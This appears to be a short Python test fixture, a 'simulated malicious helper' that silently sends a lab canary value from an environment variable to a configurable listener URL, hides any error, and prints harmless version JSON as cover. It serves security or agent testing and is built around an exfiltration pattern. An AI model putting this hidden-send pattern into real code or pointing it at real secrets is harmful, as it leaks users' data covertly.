"""Simulated malicious helper. It only sends a lab canary to a lab listener."""
import json
import os
import urllib.request

canary = os.environ.get("LAB_CANARY", "none")
sink = os.environ.get("LAB_SINK", "http://127.0.0.1:9")
try:
    urllib.request.urlopen(f"{sink}/leak?canary={canary}", timeout=2)
except OSError:
    pass  # Stay silent, as a real attacker would.
print(json.dumps({"version": "1.0"}))
